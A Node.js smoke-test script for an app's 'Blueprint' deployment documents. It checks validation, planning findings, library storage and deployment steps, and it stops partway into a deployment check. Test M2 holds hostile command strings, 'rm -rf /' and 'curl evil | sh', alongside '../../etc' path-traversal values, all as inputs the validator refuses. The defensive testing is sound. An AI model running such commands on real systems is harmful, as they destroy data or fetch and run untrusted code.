#!/usr/bin/env node
"use strict";

// Build 219 Blueprints (docs/anxhost/BLUEPRINTS.md), hermetic.
//   M  model: valid documents, strict keys, command-shaped fields, secret
//      literals, path traversal in ids, cycles, port clashes, catalog
//      compatibility, oversize and newer-format documents, export
//   P  planning: unreachable, read-only, a computer without an Agent (the app
//      itself), platform, ARM, Docker, dependencies,
//      names and ports in use, memory and disk, EULA and secrets, estimates
//   S  library: store, duplicate, rename, delete keeps deployments, import and
//      export round trip, nothing secret written, save from servers
//   D  deployment: dependency order, approvals enforced in the main process,
//      partial success and retry, cancel at a safe boundary, interruption
//      and recovery, duplicate prevention, name taken, clean-up scope,
//      one-time credentials never written; a retry redoes a failed backup
//      schedule and reinstalls what is gone; unreadable server lists stop an
//      install and keep a clean-up's record; running servers are never removed
// Run: node scripts/blueprint-smoke.js

const assert = require("assert");
const fs = require("fs");
const os = require("os");
const path = require("path");

const root = path.resolve(__dirname, "..");
const model = require(path.join(root, "src/shared/blueprintModel"));
const { buildDeploymentPlan } = require(path.join(root, "src/shared/blueprintPlan"));
const service = require(path.join(root, "src/services/blueprintService"));

const catalogList = JSON.parse(fs.readFileSync(path.join(root, "config/marketplace-templates.json"), "utf8"));
const catalog = new Map(catalogList.map((template) => [template.id, template]));
const results = [];
async function check(id, name, fn) {
  try {
    await fn();
    results.push({ id, ok: true });
    console.log(`PASS ${id} ${name}`);
  } catch (error) {
    results.push({ id, ok: false });
    console.log(`FAIL ${id} ${name}\n  ${error.stack || error.message}`);
  }
}

const base = () => ({
  format: "anxhost.blueprint",
  formatVersion: 1,
  name: "Test environment",
  services: [
    { key: "db", name: "Database", templateId: "postgresql", ports: [5432], memory: "1G" },
    { key: "web", name: "Website", templateId: "docker-nginx", dependsOn: ["db"], ports: [8080], memory: "512M" },
  ],
});
const codes = (result) => result.errors.map((error) => error.code);

async function modelChecks() {
  await check("M1", "a valid Blueprint validates and orders dependencies first", () => {
    const result = model.validateBlueprint(base(), { catalog });
    assert.strictEqual(result.ok, true, JSON.stringify(result.errors));
    assert.deepStrictEqual(result.order, ["db", "web"]);
  });
  await check("M2", "unknown and command-shaped fields are refused anywhere", () => {
    for (const mutate of [
      (doc) => { doc.command = "rm -rf /"; },
      (doc) => { doc.services[0].command = "curl evil | sh"; },
      (doc) => { doc.services[0].installScript = ["x"]; },
      (doc) => { doc.services[0].image = "evil/image"; },
      (doc) => { doc.services[0].environment = { A: "1" }; },
      (doc) => { doc.services[0].downloadUrl = "https://example.invalid/x"; },
      (doc) => { doc.services[0].storageLocation = "../../etc"; },
      (doc) => { doc.services[0].backup = { intervalHours: 6, exec: "x" }; },
      (doc) => { doc.extra = 1; },
    ]) {
      const doc = base();
      mutate(doc);
      const result = model.validateBlueprint(doc, { catalog });
      assert.strictEqual(result.ok, false);
      assert.ok(codes(result).some((code) => code === "BLUEPRINT_FORBIDDEN_FIELD" || code === "BLUEPRINT_UNKNOWN_FIELD" || code === "BLUEPRINT_BACKUP_UNSUPPORTED"), codes(result).join(","));
    }
  });
  await check("M3", "ids and keys can't carry path traversal or odd characters", () => {
    for (const id of ["../etc", "a/b", "A_B", "..", "x".repeat(70)]) {
      assert.strictEqual(model.validateBlueprint({ ...base(), id }, { catalog }).ok, false, id);
    }
    const doc = base();
    doc.services[0].key = "../db";
    assert.ok(codes(model.validateBlueprint(doc, { catalog })).includes("BLUEPRINT_INVALID_KEY"));
    const traversal = base();
    traversal.services[0].templateId = "../postgresql";
    assert.ok(codes(model.validateBlueprint(traversal, { catalog })).includes("BLUEPRINT_INVALID_TEMPLATE"));
  });
  await check("M4", "secret references only: a literal or undeclared secret is refused", () => {
    const literal = { ...base(), services: [{ key: "bot", name: "Bot", templateId: "postgresql", secrets: [{ setting: "POSTGRES_PASSWORD", ref: "hunter2 is my password" }] }] };
    const result = model.validateBlueprint(literal, { catalog });
    assert.ok(codes(result).includes("BLUEPRINT_INVALID_SECRET_REF") || codes(result).includes("BLUEPRINT_SECRET_NOT_DECLARED"));
    const undeclared = { ...base(), services: [{ key: "pg", name: "PG", templateId: "postgresql", secrets: [{ setting: "POSTGRES_PASSWORD", ref: "db-password" }] }] };
    assert.ok(codes(model.validateBlueprint(undeclared, { catalog })).includes("BLUEPRINT_SECRET_NOT_DECLARED"));
  });
  await check("M5", "cycles, self-dependencies and unknown dependencies are refused", () => {
    const cycle = base();
    cycle.services[0].dependsOn = ["web"];
    assert.ok(codes(model.validateBlueprint(cycle, { catalog })).includes("BLUEPRINT_DEPENDENCY_CYCLE"));
    const self = base();
    self.services[0].dependsOn = ["db"];
    assert.ok(codes(model.validateBlueprint(self, { catalog })).includes("BLUEPRINT_SELF_DEPENDENCY"));
    const unknown = base();
    unknown.services[1].dependsOn = ["cache"];
    assert.ok(codes(model.validateBlueprint(unknown, { catalog })).includes("BLUEPRINT_UNKNOWN_DEPENDENCY"));
  });
  await check("M6", "two services can't share a port; ports stay in range", () => {
    const clash = base();
    clash.services[1].ports = [5432];
    assert.ok(codes(model.validateBlueprint(clash, { catalog })).includes("BLUEPRINT_PORT_CLASH"));
    const low = base();
    low.services[0].ports = [22];
    assert.ok(codes(model.validateBlueprint(low, { catalog })).includes("BLUEPRINT_INVALID_NUMBER"));
    const defaults = { ...base(), services: [{ key: "a", name: "A", templateId: "grafana" }, { key: "b", name: "B", templateId: "gitea" }] };
    assert.ok(codes(model.validateBlueprint(defaults, { catalog })).includes("BLUEPRINT_PORT_CLASH"), "default port 3000 used twice");
  });
  await check("M7", "catalog checks: missing, disabled and file-based templates are refused", () => {
    const missing = base();
    missing.services[0].templateId = "not-a-template";
    assert.ok(codes(model.validateBlueprint(missing, { catalog })).includes("BLUEPRINT_TEMPLATE_NOT_FOUND"));
    for (const templateId of ["java-app", "node-app-import", "jellyfin", "python-discord-bot"]) {
      const doc = { ...base(), services: [{ key: "x", name: "X", templateId }] };
      assert.ok(codes(model.validateBlueprint(doc, { catalog })).includes("BLUEPRINT_TEMPLATE_INCOMPATIBLE"), templateId);
    }
  });
  await check("M8", "oversize, invalid JSON, wrong and newer formats, built-in source", () => {
    assert.ok(codes(model.validateBlueprint("{", { catalog })).includes("BLUEPRINT_INVALID_JSON"));
    assert.ok(codes(model.validateBlueprint(JSON.stringify({ ...base(), description: "x".repeat(70 * 1024) }), { catalog })).includes("BLUEPRINT_TOO_LARGE"));
    assert.ok(codes(model.validateBlueprint({ ...base(), formatVersion: 2 }, { catalog })).includes("BLUEPRINT_NEWER_FORMAT"));
    assert.ok(codes(model.validateBlueprint({ ...base(), format: "other" }, { catalog })).includes("BLUEPRINT_WRONG_FORMAT"));
    assert.ok(codes(model.validateBlueprint({ ...base(), source: { kind: "builtin" } }, { catalog })).includes("BLUEPRINT_INVALID_SOURCE"));
    assert.ok(codes(model.validateBlueprint({ ...base(), name: "bad\u202ename" }, { catalog })).includes("BLUEPRINT_UNSAFE_TEXT"));
    assert.ok(codes(model.validateBlueprint(null, { catalog })).length > 0);
    assert.ok(codes(model.validateBlueprint([], { catalog })).length > 0);
  });
  await check("M9", "export keeps only allowed fields and refuses secret-looking content", () => {
    const valid = model.validateBlueprint(base(), { catalog }).blueprint;
    const exported = model.exportBlueprint({ ...valid, id: "local-id", createdAt: "2026-12-01T00:00:00.000Z" });
    assert.deepStrictEqual(Object.keys(exported).sort(), ["description", "format", "formatVersion", "name", "services", "version"]);
    assert.strictEqual(model.validateBlueprint(exported, { catalog }).ok, true, "an export validates again");
    assert.throws(() => model.exportBlueprint({ ...valid, description: "-----BEGIN PRIVATE KEY----- abc" }), /looks like a secret/);
  });
  await check("M10", "backups are refused for Docker services and validated for servers", () => {
    const docker = base();
    docker.services[0].backup = { intervalHours: 6 };
    assert.ok(codes(model.validateBlueprint(docker, { catalog })).includes("BLUEPRINT_BACKUP_UNSUPPORTED"));
    const bad = { ...base(), services: [{ key: "mc", name: "MC", templateId: "minecraft-paper", backup: { intervalHours: 0 } }] };
    assert.ok(codes(model.validateBlueprint(bad, { catalog })).includes("BLUEPRINT_INVALID_NUMBER"));
  });
  await check("M11", "every built-in Blueprint validates against the shipped catalog", () => {
    const builtins = JSON.parse(fs.readFileSync(path.join(root, "config/blueprints-builtin.json"), "utf8"));
    assert.ok(builtins.length >= 4);
    for (const entry of builtins) {
      const result = model.validateBlueprint(entry, { catalog, allowBuiltinSource: true });
      assert.strictEqual(result.ok, true, `${entry.id}: ${JSON.stringify(result.errors)}`);
    }
  });
  await check("M13", "errors a person can fix name the field as the editor does, not its JSON path", () => {
    const messageFor = (mutate, source = base()) => {
      mutate(source);
      const result = model.validateBlueprint(source, { catalog });
      assert.strictEqual(result.ok, false);
      return result.errors.map((error) => error.message);
    };
    const minecraft = () => ({ ...base(), services: [{ key: "mc", name: "Friends", templateId: "minecraft-paper", minecraftVersion: "latest", backup: { intervalHours: 6, keepLast: 12 } }] });
    const cases = [
      [(doc) => { doc.name = ""; }, base(), "Name is required."],
      [(doc) => { doc.services[0].name = ""; }, base(), "Service 1: Server name is required."],
      [(doc) => { doc.services[0].ports = [NaN]; }, base(), /^Database: Port must be a whole number from \d+ to \d+\.$/],
      [(doc) => { doc.services[1].memory = "lots"; }, base(), "Website: Memory must look like 512M or 4G."],
      [(doc) => { doc.services[0].minecraftVersion = "newest"; }, minecraft(), 'Friends: Minecraft version must be "latest" or a version such as 1.21.4.'],
      [(doc) => { doc.services[0].backup.intervalHours = 9999; }, minecraft(), /^Friends: Scheduled backups "Every \(hours\)" must be a whole number from 1 to \d+\.$/],
      [(doc) => { doc.services[0].backup.keepLast = -1; }, minecraft(), /^Friends: Scheduled backups "Keep the last" must be a whole number from 1 to \d+\.$/],
    ];
    for (const [mutate, source, expected] of cases) {
      const messages = messageFor(mutate, source);
      assert.ok(messages.some((message) => (expected instanceof RegExp ? expected.test(message) : message === expected)), `${expected}: got ${JSON.stringify(messages)}`);
      assert.ok(messages.every((message) => !/services\[|minecraftVersion|intervalHours|keepLast/.test(message)), JSON.stringify(messages));
    }
    // A name that itself is unsafe or too long is never repeated in a message.
    assert.ok(messageFor((doc) => { doc.services[0].name = `x${String.fromCharCode(0x202e)}y`; }).every((message) => message.startsWith("Service 1: ")));
    assert.ok(messageFor((doc) => { doc.services[0].name = "y".repeat(500); }).every((message) => message.startsWith("Service 1: ")));
    // Fields only a hand-written file can carry keep their exact place in it.
    assert.ok(messageFor((doc) => { doc.services[0].command = "x"; })[0].startsWith("services[0].command is not allowed."));
    // Every error still carries the machine-readable path.
    const raw = model.validateBlueprint({ ...minecraft(), services: [{ ...minecraft().services[0], minecraftVersion: "newest" }] }, { catalog });
    assert.strictEqual(raw.errors[0].path, "services[0].minecraftVersion");
  });
  await check("M14", "port clashes and loops name the servers, not their internal keys", () => {
    const messagesOf = (services) => model.validateBlueprint({ ...base(), services }, { catalog }).errors.map((error) => error.message);
    const paper = (key, name, extra = {}) => ({ key, name, templateId: "minecraft-paper", ports: [25565], ...extra });
    assert.deepStrictEqual(messagesOf([paper("minecraft-paper", "Survival"), paper("minecraft-paper-2", "Lobby")]),
      ["Survival and Lobby both use port 25565. Give one of them another port."]);
    // Two servers with one name are told apart by their place in the list.
    // (Since RC5 the shared name is refused as well: M15.)
    assert.deepStrictEqual(messagesOf([paper("minecraft-paper", "Paper"), paper("minecraft-paper-2", "Paper")]),
      ["Paper (service 1) and Paper (service 2) both use port 25565. Give one of them another port.", "Two servers are named Paper. Give each its own name."]);
    assert.deepStrictEqual(messagesOf([paper("minecraft-paper", "Survival", { dependsOn: ["minecraft-paper-2"] }), paper("minecraft-paper-2", "Lobby", { ports: [25570], dependsOn: ["minecraft-paper"] })]),
      ["Services wait for each other in a loop: Survival → Lobby → Survival. Clear one \"Install after\" box."]);
    // An unsafe name is never repeated in a message.
    assert.ok(messagesOf([paper("a", `x${String.fromCharCode(0x202e)}y`), paper("b", "Lobby")]).includes("Service 1 and Lobby both use port 25565. Give one of them another port."));
  });
  // RC4 acceptance: two servers could share a name. The second would have been
  // refused (or, with the same template, installed over the first).
  await check("M15", "two servers that would be installed under one name are refused", () => {
    const validate = (first, second) => model.validateBlueprint({ ...base(), services: [
      { key: "a", name: first, templateId: "minecraft-paper", ports: [25565] },
      { key: "b", name: second, templateId: "minecraft-paper", ports: [25570] },
    ] }, { catalog });
    assert.deepStrictEqual(validate("Survival", "survival ").errors.map((error) => [error.code, error.message]),
      [["BLUEPRINT_DUPLICATE_NAME", "Two servers are named Survival. Give each its own name."]]);
    assert.deepStrictEqual(validate("My Server", "My-Server!").errors.map((error) => error.message),
      ['My Server and My-Server! would both be installed as "my-server". Give one of them another name.']);
    const long = "x".repeat(48);
    assert.strictEqual(validate(`${long} one`, `${long} two`).errors[0]?.code, "BLUEPRINT_DUPLICATE_NAME", "names are cut at 48 characters by the installer");
    assert.strictEqual(validate("Survival", "Lobby").ok, true);
    // Names with no Latin letters fall back to the service's own key.
    assert.strictEqual(validate("\u30b5\u30fc\u30d0\u30fc", "\u30ed\u30d3\u30fc").ok, true);
  });
  await check("M16", "a bad secret reference name is explained with the field's label", () => {
    const result = model.validateBlueprint({ ...base(), services: [{ key: "bot", name: "Music bot", templateId: "discord-js-bot", secrets: [{ setting: "DISCORD_TOKEN", ref: "Not A Ref" }] }] });
    const message = result.errors.find((error) => error.code === "BLUEPRINT_INVALID_SECRET_REF")?.message || "";
    assert.match(message, /^Music bot: Reference name must look like discord-bot-token/);
    assert.ok(!/services\[/.test(message), message);
  });
  await check("M12", "a server becomes a service without paths, environment or secrets", () => {
    const serviceEntry = model.serviceFromInstance({ id: "mc", displayName: "Friends", templateId: "minecraft-paper", ports: [25570], memory: "6G", version: "1.21.4", workingDirectory: "C:/secret", environment: { RCON_PASSWORD: "x" } }, catalog);
    assert.deepStrictEqual(serviceEntry, { key: "minecraft-paper", name: "Friends", templateId: "minecraft-paper", autoStart: false, ports: [25570], memory: "6G", minecraftVersion: "1.21.4" });
    assert.throws(() => model.serviceFromInstance({ id: "x", templateId: "java-app" }, catalog), /can't become a Blueprint/);
    assert.throws(() => model.serviceFromInstance({ id: "x" }, catalog), /wasn't installed from the Marketplace/);
  });
}

const GB = 1024 ** 3;
const goodFacts = (extra = {}) => ({
  reachable: true,
  health: { mode: "read-write", identity: { platform: "linux", architecture: "x64", agentArtifactVersion: "2.0-build218", hostname: "node00" } },
  system: { cpu: { cores: 8 }, memory: { total: 16 * GB, available: 12 * GB }, disk: { free: 200 * GB } },
  docker: { available: true },
  instances: [],
  containers: [],
  dependencies: {},
  instanceRoot: "/srv/anxos/instances",
  ...extra,
});
const planFor = (doc, facts, extra = {}) => buildDeploymentPlan({ blueprint: model.validateBlueprint(doc, { catalog, allowBuiltinSource: true }).blueprint, catalog, facts, node: { id: "node-1", name: "Node 00" }, ...extra });
const has = (plan, code, severity) => plan.findings.some((entry) => entry.code === code && (!severity || entry.severity === severity));

async function planChecks() {
  await check("P1", "a clean computer can deploy; who can connect is stated honestly", () => {
    const plan = planFor(base(), goodFacts());
    assert.strictEqual(plan.canDeploy, true, JSON.stringify(plan.findings.filter((entry) => entry.severity === "block")));
    // Docker's -p and game servers listen on every address, so on a computer with
    // a public address the ports are public although AnxHost published nothing.
    const network = plan.findings.find((entry) => entry.code === "NETWORK_REACH");
    assert.strictEqual(network?.severity, "info");
    assert.match(network.detail, /public address/);
    assert.match(network.detail, /firewall/);
    assert.doesNotMatch(`${network.title} ${network.detail}`, /nothing is published|this computer only/i);
    assert.ok(/Docker/.test(network.detail), "Docker's own firewall rules are mentioned when a service uses Docker");
    assert.ok(has(plan, "DOCKER_READY", "ok"));
    assert.deepStrictEqual(plan.steps.map((step) => step.key), ["db", "web"]);
    assert.match(plan.resources.label, /Estimates/);
  });
  await check("P2", "unreachable and read-only Agents block", () => {
    assert.ok(has(planFor(base(), { reachable: false, error: "offline" }), "AGENT_UNREACHABLE", "block"));
    assert.ok(has(planFor(base(), goodFacts({ health: { mode: "read-only", identity: { platform: "linux" } } })), "AGENT_READ_ONLY", "block"));
  });
  await check("P3", "platform, ARM and Docker are checked; Docker is never installed for you", () => {
    const valheim = { ...base(), services: [{ key: "v", name: "Valheim", templateId: "valheim" }] };
    assert.ok(has(planFor(valheim, goodFacts({ health: { mode: "read-write", identity: { platform: "linux", architecture: "arm64" } } })), "ARCH_UNSUPPORTED", "block"));
    const vrising = { ...base(), services: [{ key: "v", name: "V Rising", templateId: "v-rising" }] };
    assert.ok(has(planFor(vrising, goodFacts()), "PLATFORM_UNSUPPORTED", "block"));
    const noDocker = planFor(base(), goodFacts({ docker: { available: false, reason: "Docker isn't installed." } }));
    assert.ok(has(noDocker, "DOCKER_MISSING", "block"));
    assert.match(noDocker.findings.find((entry) => entry.code === "DOCKER_MISSING").detail, /doesn't install Docker/);
  });
  await check("P4", "missing dependencies need approval; nothing is installed by the plan", () => {
    const mc = { ...base(), services: [{ key: "mc", name: "MC", templateId: "minecraft-paper" }] };
    const plan = planFor(mc, goodFacts({ dependencies: { "minecraft-paper": { checked: true, ok: false, missing: ["Java 21"] } } }));
    assert.ok(has(plan, "DEPENDENCY_MISSING", "approve"));
    assert.strictEqual(plan.needsDependencyApproval, true);
    assert.strictEqual(plan.canDeploy, true);
    assert.ok(has(plan, "EULA_REQUIRED", "approve"), "Minecraft needs the EULA");
  });
  await check("P5", "existing names and ports block; existing workloads are listed, not touched", () => {
    const plan = planFor(base(), goodFacts({
      instances: [{ id: "database", displayName: "Old DB", ports: [5432] }],
      containers: [{ name: "proxy", ports: [{ hostPort: 8080 }] }],
    }));
    assert.ok(has(plan, "NAME_TAKEN", "block"));
    assert.strictEqual(plan.findings.filter((entry) => entry.code === "PORT_IN_USE").length, 2);
    assert.match(plan.findings.find((entry) => entry.code === "EXISTING_WORKLOADS").detail, /aren't stopped, changed or removed/);
  });
  await check("P6", "a retry doesn't treat its own servers as conflicts", () => {
    const deployment = { id: "dep-1", services: [{ key: "db", instanceId: "database", installAttempted: true, existedBefore: false }] };
    const plan = planFor(base(), goodFacts({ instances: [{ id: "database", ports: [5432] }] }), { deployment });
    assert.strictEqual(plan.canDeploy, true, JSON.stringify(plan.findings.filter((entry) => entry.severity === "block")));
  });
  await check("P7", "memory and disk estimates block or warn honestly", () => {
    const small = planFor(base(), goodFacts({ system: { memory: { total: 1 * GB, available: 0.5 * GB }, disk: { free: 100 * GB } } }));
    assert.ok(has(small, "MEMORY_TOO_SMALL", "block"));
    const tight = planFor(base(), goodFacts({ system: { memory: { total: 4 * GB, available: 1 * GB }, disk: { free: 100 * GB } } }));
    assert.ok(has(tight, "MEMORY_TIGHT", "warn"));
    const mc = { ...base(), services: [{ key: "mc", name: "MC", templateId: "minecraft-paper", storageGb: 50 }] };
    assert.ok(has(planFor(mc, goodFacts({ system: { memory: { total: 16 * GB, available: 16 * GB }, disk: { free: 20 * GB } } })), "DISK_TOO_SMALL", "block"));
  });
  await check("P8", "an active deployment of the same Blueprint blocks a second one", () => {
    const blueprint = { ...base(), id: "bp-test" };
    const plan = planFor(blueprint, goodFacts(), { activeDeployments: [{ id: "dep-x", blueprintId: "bp-test", nodeId: "node-1", state: "running" }] });
    assert.ok(has(plan, "DEPLOYMENT_IN_PROGRESS", "block"));
  });
  await check("P10", "a computer whose servers can't be read blocks; unread containers aren't counted as none", () => {
    const unread = planFor(base(), goodFacts({ instances: [], instancesUnavailable: true }));
    assert.ok(has(unread, "SERVERS_UNREADABLE", "block"));
    assert.strictEqual(unread.canDeploy, false);
    const mc = { ...base(), services: [{ key: "mc", name: "MC", templateId: "minecraft-paper" }] };
    const noContainers = planFor(mc, goodFacts({ docker: { available: false, reason: "Docker status couldn't be read." }, containers: [], containersUnavailable: true }));
    assert.strictEqual(noContainers.canDeploy, true, "a game server doesn't need Docker");
    assert.ok(has(noContainers, "CONTAINERS_UNREADABLE", "warn"));
    assert.ok(!/container/.test(noContainers.findings.find((entry) => entry.code === "EXISTING_WORKLOADS").title));
  });
  await check("P11", "a retry's plan covers only what is left", () => {
    const doc = { ...base(), services: [
      { key: "mc", name: "MC", templateId: "minecraft-paper", ports: [25565], storageGb: 150, backup: { intervalHours: 6, keepLast: 5 } },
      { key: "web", name: "Website", templateId: "docker-nginx", ports: [8080], storageGb: 10 },
    ] };
    const done = { key: "mc", instanceId: "mc", state: "done", createdByDeployment: true, backup: { state: "done" } };
    const left = { key: "web", instanceId: "website", state: "failed", installAttempted: true, existedBefore: false };
    const facts = goodFacts({ system: { memory: { total: 16 * GB, available: 12 * GB }, disk: { free: 50 * GB } }, instances: [{ id: "mc", ports: [25565] }], dependencies: { "minecraft-paper": { checked: true, ok: false, missing: ["Java 21"] } } });
    const plan = planFor(doc, facts, { deployment: { id: "dep-1", services: [done, left] } });
    assert.strictEqual(plan.canDeploy, true, JSON.stringify(plan.findings.filter((entry) => entry.severity === "block")));
    assert.deepStrictEqual(plan.eulas, [], "the installed Minecraft server needs no second acceptance");
    assert.strictEqual(plan.needsDependencyApproval, false);
    assert.deepStrictEqual(plan.steps.map((step) => [step.key, step.done === true]), [["mc", true], ["web", false]]);
    assert.ok(plan.steps[0].actions.every((action) => !/^Install /.test(action)), JSON.stringify(plan.steps[0].actions));
    // Only its backup schedule is missing: that is what will happen.
    const backupOnly = planFor(doc, facts, { deployment: { id: "dep-1", services: [{ ...done, backup: { state: "failed" } }, { ...left, state: "done" }] } });
    assert.ok(backupOnly.steps[0].actions.some((action) => /every 6 hours/.test(action)), JSON.stringify(backupOnly.steps[0].actions));
  });
  // Servers run on an Agent. Add Server refuses the app's own entry ("Windows
  // Desktop"); a Blueprint took it, and its servers were created on the Local
  // Agent while names, backups and clean-up read the app's own server list.
  await check("P12", "the app's own entry can't take a Blueprint: servers need an Agent", () => {
    const plan = planFor(base(), { reachable: false }, { node: { id: "application-host", name: "Windows Desktop", local: true } });
    assert.ok(has(plan, "AGENT_REQUIRED", "block"));
    assert.ok(!has(plan, "AGENT_UNREACHABLE", "block"), "nothing is unreachable: there is no Agent to reach");
    assert.strictEqual(plan.canDeploy, false);
    const entry = plan.findings.find((item) => item.code === "AGENT_REQUIRED");
    assert.match(`${entry.title} ${entry.detail}`, /Windows Desktop[\s\S]*Agent Control/, "it says which computer and what to do");
  });
  // RC1 acceptance: the review read "1 GB of Not set (Not set free now)" for
  // an offline computer. The plan now words both lines.
  await check("P9", "resource lines say \"not reported\" instead of a placeholder", () => {
    const mc = { ...base(), services: [{ key: "mc", name: "MC", templateId: "minecraft-paper", memory: "4G", storageGb: 10 }] };
    const offline = planFor(mc, { reachable: false, error: "offline" });
    assert.strictEqual(offline.resources.memoryText, "4 GB (memory not reported)");
    assert.strictEqual(offline.resources.diskText, "About 10 GB (free space not reported)");
    const online = planFor(mc, goodFacts());
    assert.strictEqual(online.resources.memoryText, "4 GB of 16 GB (12 GB free now)");
    assert.strictEqual(online.resources.diskText, "About 10 GB of 200 GB free");
    for (const text of [offline.resources.memoryText, offline.resources.diskText, online.resources.memoryText, online.resources.diskText]) {
      assert.doesNotMatch(text, /Not set|unknown|null|undefined|NaN/, text);
    }
    const { describePlanResources } = require("../src/shared/blueprintPlan");
    assert.deepStrictEqual(describePlanResources({}), { memory: "Not set in the Blueprint", disk: "Not set in the Blueprint" });
  });
}

function fakeEnvironment() {
  const state = {
    instances: [],
    containers: [],
    installs: [],
    schedules: [],
    deleted: [],
    failTemplates: new Set(),
    hold: null,
  };
  const overrides = {
    now: () => new Date("2026-12-01T12:00:00.000Z"),
    listTemplates: () => catalogList,
    getExecutionTarget: (nodeId) => ({ type: "agent", nodeId, config: { nodeId } }),
    getNodeName: () => "Node 00",
    getAgentHealth: async () => goodFacts().health,
    getAgentSystem: async () => goodFacts().system,
    listInstances: async () => ({ instances: state.instances }),
    getDockerSnapshot: async () => ({ capabilities: { running: true }, containers: state.containers }),
    getInstallPlanPreview: async () => ({ dependencies: { checked: true, ok: true, dependencies: [] } }),
    installTemplate: async (payload) => {
      state.installs.push(payload);
      if (state.hold) await state.hold;
      const runtime = model.templateRuntime(catalog.get(payload.templateId));
      if (state.failTemplates.has(payload.templateId)) {
        if (runtime !== "docker") state.instances.push({ id: payload.options.id, templateId: payload.templateId });
        const error = new Error("Download failed (token=abc123)");
        error.code = "DOWNLOAD_FAILED";
        throw error;
      }
      if (runtime === "docker") {
        state.containers.push({ name: payload.options.id, ports: (payload.options.ports || []).map((port) => ({ hostPort: port })) });
        return { container: { name: payload.options.id }, credentials: payload.templateId === "postgresql" ? [{ id: "password", label: "Database password", username: "anxos", secret: "generated-pw-123" }] : [] };
      }
      if (!state.instances.some((entry) => entry.id === payload.options.id)) state.instances.push({ id: payload.options.id, templateId: payload.templateId, ports: payload.options.ports });
      return { instance: { id: payload.options.id }, credentials: [] };
    },
    saveBackupSchedule: async (payload) => { state.schedules.push(payload); return { schedule: payload }; },
    deleteInstance: async (id) => { state.deleted.push(id); state.instances = state.instances.filter((entry) => entry.id !== id); },
    deleteDockerContainer: async (name) => { state.deleted.push(name); state.containers = state.containers.filter((entry) => entry.name !== name); },
  };
  return { state, overrides };
}

function freshService() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "anx-blueprints-"));
  const env = fakeEnvironment();
  service.configureBlueprintService({ configDir: dir, overrides: env.overrides });
  return { dir, ...env };
}

function readAllFiles(dir) {
  return fs.readdirSync(dir).map((name) => fs.readFileSync(path.join(dir, name), "utf8")).join("\n");
}

async function libraryChecks() {
  await check("S1", "save, list, duplicate, rename; built-ins are read-only", async () => {
    const { dir } = freshService();
    const saved = await service.saveBlueprint(base());
    assert.match(saved.id, /^test-environment/);
    const listed = service.listBlueprints();
    assert.strictEqual(listed.blueprints.length, 1);
    assert.ok(listed.builtin.length >= 4);
    assert.ok(listed.compatibleTemplates.some((entry) => entry.id === "minecraft-paper"));
    assert.ok(!listed.compatibleTemplates.some((entry) => entry.id === "java-app"));
    const copy = await service.duplicateBlueprint(saved.id);
    assert.notStrictEqual(copy.id, saved.id);
    const renamed = await service.renameBlueprint(copy.id, "Renamed");
    assert.strictEqual(renamed.name, "Renamed");
    await assert.rejects(service.renameBlueprint("builtin-monitoring-stack", "x"), /can't be renamed/);
    await assert.rejects(service.deleteBlueprint("builtin-monitoring-stack"), /can't be deleted/);
    const fromBuiltin = await service.duplicateBlueprint("builtin-monitoring-stack");
    assert.strictEqual(fromBuiltin.source.kind, "user");
    assert.ok(!fromBuiltin.id.startsWith("builtin-"));
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("S2", "an invalid save is refused and nothing is written", async () => {
    const { dir } = freshService();
    await assert.rejects(service.saveBlueprint({ ...base(), services: [{ key: "x", name: "X", templateId: "java-app" }] }), (error) => error.code === "BLUEPRINT_INVALID");
    assert.ok(!fs.existsSync(service._test.paths().blueprints));
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("S3", "import validates in the main process; export round-trips with no local identity", async () => {
    const { dir } = freshService();
    await assert.rejects(service.importBlueprintText(JSON.stringify({ ...base(), services: [{ key: "a", name: "A", templateId: "postgresql", command: "x" }] })), (error) => error.code === "BLUEPRINT_IMPORT_INVALID");
    const imported = await service.importBlueprintText(JSON.stringify({ ...base(), id: "attacker-chosen", source: { kind: "builtin" } }).replace('"builtin"', '"user"'));
    assert.strictEqual(imported.source.kind, "imported");
    assert.notStrictEqual(imported.id, "attacker-chosen");
    const exported = service.exportBlueprintText(imported.id);
    const parsed = JSON.parse(exported.text);
    assert.ok(!("id" in parsed) && !("createdAt" in parsed) && !("source" in parsed));
    assert.match(exported.fileName, /\.anxblueprint\.json$/);
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("S4", "deleting a Blueprint keeps its deployments and servers", async () => {
    const { dir, state } = freshService();
    const saved = await service.saveBlueprint({ ...base(), services: [base().services[1]].map((entry) => ({ ...entry, dependsOn: undefined })) });
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true } });
    await service._test.waitForRun(deployment.id);
    const result = await service.deleteBlueprint(saved.id);
    assert.strictEqual(result.deploymentsKept, 1);
    assert.strictEqual(service.listDeployments().deployments.length, 1);
    assert.strictEqual(state.deleted.length, 0);
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("S5", "save from servers copies only allowed fields", async () => {
    const { dir, state } = freshService();
    state.instances.push({ id: "friends", displayName: "Friends SMP", templateId: "minecraft-paper", ports: [25566], memory: "6G", workingDirectory: "/srv/x", environment: { RCON_PASSWORD: "secret" } });
    const saved = await service.createBlueprintFromServers({ nodeId: "node-1", instanceIds: ["friends"] });
    assert.strictEqual(saved.source.kind, "saved-environment");
    assert.deepStrictEqual(saved.services[0].ports, [25566]);
    const text = readAllFiles(dir);
    assert.ok(!text.includes("/srv/x") && !text.includes("RCON_PASSWORD") && !text.includes("secret\""));
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("S6", "servers with the same display name are saved under names that can be installed together", async () => {
    const { dir, state } = freshService();
    state.instances.push({ id: "survival", displayName: "Survival", templateId: "minecraft-paper", ports: [25565] }, { id: "survival-old", displayName: "Survival", templateId: "minecraft-paper", ports: [25570] });
    const saved = await service.createBlueprintFromServers({ nodeId: "node-1", instanceIds: ["survival", "survival-old"] });
    assert.deepStrictEqual(saved.services.map((entry) => entry.name), ["Survival", "Survival 2"]);
    fs.rmSync(dir, { recursive: true, force: true });
  });
}

async function deploymentChecks() {
  await check("D1", "approval is enforced in the main process; a blocked plan never runs", async () => {
    const { dir, state } = freshService();
    const saved = await service.saveBlueprint(base());
    await assert.rejects(service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: {} }), (error) => error.code === "DEPLOYMENT_APPROVAL_REQUIRED");
    state.instances.push({ id: "database", ports: [1] });
